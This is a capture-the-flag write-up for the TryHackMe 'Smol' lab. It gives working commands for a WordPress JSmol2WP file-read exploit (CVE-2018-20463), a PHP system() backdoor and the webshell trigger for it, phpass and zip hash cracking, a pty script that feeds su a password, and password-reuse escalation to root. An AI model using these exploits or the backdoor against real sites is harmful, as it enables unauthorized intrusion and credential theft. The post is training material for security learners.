---
title: "TryHackMe Smol: WordPress LFI to RCE and Password-Reuse Root"
date: 2026-12-23T10:30:00+05:30
lastmod: 2026-12-23T10:30:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-smol/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - boot2root
  - wordpress
  - local file inclusion
  - JSmol2WP
  - CVE-2018-20463
  - phpass
  - john the ripper
  - privilege escalation
  - password reuse
  - sudo

draft: false
description: "TryHackMe Smol walkthrough: a JSmol2WP LFI leaks the WordPress DB creds, a backdoored plugin gives RCE, and password reuse chains to a sudo-ALL root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Smol |![Smol room icon](https://cdn-images.tryhackme.com/room-icons/618b3fa52f0acc0061fb0172-1718816164594)|

Smol is a medium boot-to-root that lives up to its one-line brief: "test your enumeration skills." There is no single clever exploit carrying the box. Instead it is a WordPress foothold followed by a long chain of small reads, each one handing you the key to the next user, until a stash of old credentials lands you on an account with full sudo. The lesson the box keeps hammering is password reuse: the same secret shows up in a WordPress hash, a backup archive, and a Linux login, and following it is the whole game.

Every command below ran from the TryHackMe AttackBox against the target at `10.48.183.174`. I added the vhost to the AttackBox `/etc/hosts` and worked the chain over SSH once each user was reachable.

## Recon

A default nmap pass finds only SSH and HTTP, and the web root redirects to a named vhost.

```bash
nmap -sC -sV -oN nmap.txt 10.48.183.174
  # 22/tcp open ssh     OpenSSH 8.2p1 Ubuntu
  # 80/tcp open http    Apache httpd 2.4.41  -> redirect to http://www.smol.thm
echo '10.48.183.174 www.smol.thm smol.thm' >> /etc/hosts
```

With the host header fixed, `http://www.smol.thm` serves a stock WordPress site. A quick look at the plugins shows **JSmol2WP**, which is the thread to pull.

## Foothold: the JSmol2WP LFI (CVE-2018-20463)

JSmol2WP ships a `getRawDataFromDatabase` endpoint that happily fetches a `php://filter` URL, which turns into an arbitrary local file read. Pointing it at `wp-config.php` and base64-decoding the result gives the database credentials.

```bash
curl -s "http://www.smol.thm/wp-content/plugins/jsmol2wp/php/jsmol.php?call=getRawDataFromDatabase&query=php://filter/resource=../../../../wp-config.php" \
  | grep -oE "define\( ?'DB_[A-Z]+', ?'[^']*'"
  # define('DB_NAME', 'wordpress')
  # define('DB_USER', 'wpuser')
  # define('DB_PASSWORD', 'kbLSF2Vop#lw3rjDZ629*Z%G')
```

The LFI reads source as well as config. Dumping the custom **Hello Dolly** plugin shows it is backdoored: a `system()` call wired to the `admin_notices` action, so it only fires inside an authenticated wp-admin session.

```php
// wp-content/plugins/hello.php (excerpt)
function hello_dolly() {
    ...
    if (isset($_GET["cmd"])) { system($_GET["cmd"]); }
}
add_action('admin_notices', 'hello_dolly');
```

## WordPress login and RCE as www-data

The database password is reused for the `wpuser` WordPress account, so logging in to `/wp-login.php` is enough to get an authenticated session. Any authenticated request to the admin dashboard with a `cmd` parameter then runs as **www-data**, because that is when `admin_notices` fires.

```bash
  # log in and keep the cookie jar
curl -s -c cj.txt -d 'log=wpuser&pwd=kbLSF2Vop#lw3rjDZ629*Z%G&wp-submit=Log+In' \
  http://www.smol.thm/wp-login.php -o /dev/null

  # trigger the backdoor; www-data can write the uploads dir, so send output there
curl -s -b cj.txt "http://www.smol.thm/wp-admin/index.php?cmd=id%3Eweb/uploads/o.txt" -o /dev/null
curl -s http://www.smol.thm/wp-content/uploads/o.txt
  # uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Dropping command output into `wp-content/uploads/` and curling it back is a clean, HTML-free output channel for the webshell.

## Looting the WordPress hashes

www-data cannot read the user home directories, but it can reach MySQL with the config creds. The `wp_users` table holds phpass hashes for every account.

```bash
mysql -u wpuser -p'kbLSF2Vop#lw3rjDZ629*Z%G' wordpress \
  -e "SELECT user_login,user_pass FROM wp_users;"
  # admin  $P$B...
  # wpuser $P$B...
  # diego  $P$BWFBcbXdzGrsjnbc54Dr3Erff4JPwv1
  # gege   $P$B...
  # think  $P$B...
  # xavi   $P$B...
```

On a no-GPU AttackBox, John is faster than Hashcat for phpass. Only diego's hash falls to a plain rockyou run, and the password is nicely themed:

```bash
john --format=phpass --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
  # diego:sandiegocalifornia
```

## User flag: becoming diego

SSH is key-only (password auth is refused), so the cracked password is no good for a direct login. It is good for `su`, which the webshell can drive with a small pty helper so `su` gets the controlling terminal it insists on:

```python
  # p.py: su to a user over a pty and feed the password
import pty, os, sys, time
u, pw, cmd = sys.argv[1], sys.argv[2], sys.argv[3]
pid, fd = pty.fork()
if pid == 0:
    os.execvp("su", ["su", u, "-c", cmd])
else:
    time.sleep(0.5); os.write(fd, (pw + "\n").encode()); time.sleep(1.5)
    while True:
        try: d = os.read(fd, 4096)
        except OSError: break
        if not d: break
        sys.stdout.buffer.write(d)
```

Running `p.py diego sandiegocalifornia 'cat /home/diego/user.txt'` through the backdoor reads the first flag:

```text
uid=1002(diego) gid=1002(diego) groups=1002(diego),1005(internal)
45edaec653ff9ee06236b7ce72b86963
```

**User flag: `45edaec653ff9ee06236b7ce72b86963`.** From the same su session I appended my own key to `/home/diego/.ssh/authorized_keys`, which gives a stable SSH shell as diego to work the rest of the box.

## diego to think: a world-readable private key

diego belongs to the `internal` group, so it can enter the other users' home directories. think's `.ssh` directory is group-readable, and its private key is left world-readable:

```bash
ls -la /home/think/.ssh
  # -rwxr-xr-x 1 think think 2602 id_rsa      <- readable by anyone
cat /home/think/.ssh/id_rsa > think_key && chmod 600 think_key
ssh -i think_key think@10.48.183.174 id
  # uid=1000(think) gid=1000(think) groups=1000(think),1004(dev),1005(internal)
```

think can sudo but needs a password I do not have yet. What think does have is read access to two planted artifacts.

## think to gege: the leftover SQL backup

`/opt/wp_backup.sql` is a world-readable database dump, an older snapshot whose `wp_users` hashes differ from the live table. Cracking those is the point. gege's old hash is a plain rockyou word:

```bash
scp -i think_key think@10.48.183.174:/opt/wp_backup.sql .
grep -aoE "'(\w+)', '(\\\$P\\\$[^']+)'" wp_backup.sql   # map login -> hash
john --format=phpass --wordlist=rockyou.txt backup_hashes.txt
  # gege:hero_gege@hotmail.com
```

That password works for `su gege`. gege is in the `dev` group alongside think, and more usefully it owns a file nobody else can read.

## gege to xavi: a password-protected backup

gege's home holds `wordpress.old.zip`, a 32 MB archive readable only by the `gege` group. From the gege session I copied it somewhere think could reach, pulled it to the AttackBox, and found it encrypted. `zip2john` plus rockyou cracks the archive password, which turns out to be the same `hero_gege@hotmail.com` again:

```bash
zip2john wordpress.old.zip > zip.hash
john --wordlist=rockyou.txt zip.hash
  # wordpress.old.zip:hero_gege@hotmail.com
unzip -P 'hero_gege@hotmail.com' wordpress.old.zip
grep -iE "DB_USER|DB_PASSWORD" wordpress.old/wp-config.php
  # define('DB_USER', 'xavi')
  # define('DB_PASSWORD', 'P@ssw0rdxavi@')
```

The old config was written when **xavi** owned the database, and that password is reused for xavi's Linux account.

## Root: xavi has it all

`su xavi` with `P@ssw0rdxavi@` works, and xavi's sudo rights are the end of the road:

```bash
  # planted my key as xavi for a clean tty, then:
ssh -i key xavi@10.48.183.174
echo 'P@ssw0rdxavi@' | sudo -S -l
  # User xavi may run the following commands on ip-10-48-183-174:
  #     (ALL : ALL) ALL
echo 'P@ssw0rdxavi@' | sudo -S cat /root/root.txt
  # uid=0(root) gid=0(root) groups=0(root)
  # bf89ea3ea01992353aef1f576214d4e4
```

**Root flag: `bf89ea3ea01992353aef1f576214d4e4`.**

![Running sudo as xavi returns uid=0(root) and the root flag bf89ea3ea01992353aef1f576214d4e4 on the Smol target](/img/thm-smol/03-root-flag.png)

Both answers submitted, the room sits at 100 percent.

![TryHackMe Smol room completed, both the user flag and root flag accepted](/img/thm-smol/04-room-complete.jpg)

## Takeaways

The box has no exotic exploit, just a disciplined chain of enumeration and one bad habit repeated across a whole team.

- **One LFI unravels everything.** The JSmol2WP `php://filter` read (CVE-2018-20463) leaked both the config and the backdoored plugin source. A read primitive on a config file is almost always a credential leak.
- **A backdoor needs its trigger.** The Hello Dolly `system()` call only fired on `admin_notices`, so the RCE was gated on an authenticated session. The reused DB password opened that session.
- **Password reuse is the whole privesc.** `hero_gege@hotmail.com` unlocked both a Linux login and a zip; `P@ssw0rdxavi@` moved from an old DB config to a sudo-ALL Linux account. Cracked and leaked secrets are worth trying everywhere, not just where you found them.
- **World-readable secrets travel.** A private SSH key and a database backup left group- or world-readable were the hinge between every user. On a real host, those file modes are the finding.
